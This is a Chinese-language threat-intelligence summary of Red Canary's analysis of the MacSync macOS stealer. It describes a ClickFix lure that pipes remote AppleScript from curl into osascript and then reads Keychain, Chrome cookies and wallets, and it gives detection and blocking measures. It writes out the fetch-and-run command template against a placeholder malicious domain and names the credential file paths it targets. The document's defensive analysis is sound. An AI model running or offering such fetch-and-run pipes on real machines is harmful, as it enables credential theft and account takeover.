# Red Canary MacSync `curl | osascript` 无落盘管道窃取钥匙串与 Chrome 会话链

- **追踪批次**：`Hop 216B`（v8.5.0｜每日 RSI 闭环）
- **涉及地区**：全球（macOS 桌面与开发者终端）
- **披露/更新时间**：2025-12-18
- **所属子类**：`M3/M4（ClickFix 粘贴执行 + curl 直接管道喂入 osascript 无落盘窃取钥匙串）`（macOS）
- **§0 准入自检**：通过（具备明确 App/界面诱骗或端侧授权边界突破环节、完整四阶段交互链及端侧四层检测落地）

## 1. 机制与诱骗面综述

Red Canary 于 2025 年 12 月 18 日发布的威胁情报洞察深入拆解了 MacSync（原名 Mac.c Stealer）极具隐蔽性的无落盘（Fileless）AppleScript 执行链：攻击者通过粘贴执行（Paste-and-Run / ClickFix）诱骗 macOS 用户在 Terminal 中运行伪造 `Mac OS X 10_15_7` User-Agent 的 `curl` 命令，将远端服务器返回的恶意 AppleScript 代码**直接通过管道输入内置 `osascript` 执行**而不在磁盘留下 `.scpt` 脚本文件，彻底规避 Gatekeeper 与传统文件落地扫描；随后直接调用系统 `cat` 命令导出用户 macOS 钥匙串、Chrome 会话 Cookie、支付卡数据与加密货币钱包。

## 2. 端侧四阶段交互链

1. 【阶段1·ClickFix 粘贴执行诱导】攻击者搭建仿冒软件安装或系统修复页面，诱导 macOS 用户复制单行命令并粘贴至 Terminal 运行。
2. 【阶段2·伪装 User-Agent 的 curl 直接管道喂入 osascript】终端执行 `curl -A "Mac OS X 10_15_7" -fsSL <恶意域名>` 拉取远端 AppleScript 并直接经管道传入 `osascript`，全程脚本不落盘、不带 `quarantine` 标志、跳过 Gatekeeper。
3. 【阶段3·利用内置命令行工具采集钥匙串与浏览器会话】在内存执行态下通过 AppleScript 联动系统 `cat` 等内置工具读取登录钥匙串（Keychain）、Chrome 网页会话 Cookie、支付卡信息与加密货币钱包数据。
4. 【阶段4·打包回传与快速账号接管】将采集到的钥匙串与活跃浏览器 Cookie 外传至攻击者服务器，直接复用会话绕过多因素认证（MFA）。

## 3. 核心要点提炼

- 相比将 `.scpt` 落盘 `/tmp/` 的传统 AMOS 变种，MacSync 采用 `curl ... | osascript` 纯内存管道执行，大幅削弱基于磁盘文件监控的静态杀软检测率。
- 刻意伪造 `Mac OS X 10_15_7` User-Agent 绕过服务端简易过滤，并用 `cat` 等极简原生命令读取钥匙串与浏览器配置，极具 LOLBins 隐蔽性。
- 检测关键在于命令行父子进程树审计（`Terminal`/`zsh` 下同时出现 `curl` 管道连接 `osascript` 与访问钥匙串/Chrome 路径）。

## 4. 防御与检测落地（SG + HSDR + page-tagger + 3B Agent）

- **SG（静态/安装前置风控）**：在浏览器剪贴板安全策略中阻断网页向剪贴板写入含 `curl` 与 `osascript` 管道组合的一键复制命令；对非常见高危后缀（`.top`/`.xyz`/`.site`）的终端外联实施域名信誉拦截。
- **HSDR（端侧运行时行为审计）**：基于 ESF 监测 `curl` 标准输出经匿名管道直接喂入 `osascript`，以及 `osascript` 子进程调用 `cat` 读取 `~/Library/Keychains` 或 `~/Library/Application Support/Google/Chrome` 的高危行为链。
- **page-tagger（界面与话术语义识别）**：精准识别要求用户打开 macOS Terminal 粘贴单行 `curl` 修复/安装命令的 ClickFix 钓鱼界面。
- **3B Agent（端侧交互拦截与实时提示）**：3B Agent 在检测到终端即将执行 `curl ... | osascript` 远程脚本管道时立即拦截并提示“该命令会直接在内存中运行远程窃密脚本并读取您的钥匙串”。

## 5. 一手验证来源

- [Red Canary — Intelligence Insights: December 2025 (MacSync Stealer curl | osascript Pipeline)](https://redcanary.com/blog/threat-intelligence/intelligence-insights-december-2025/)（收录日期：2026-12-08）
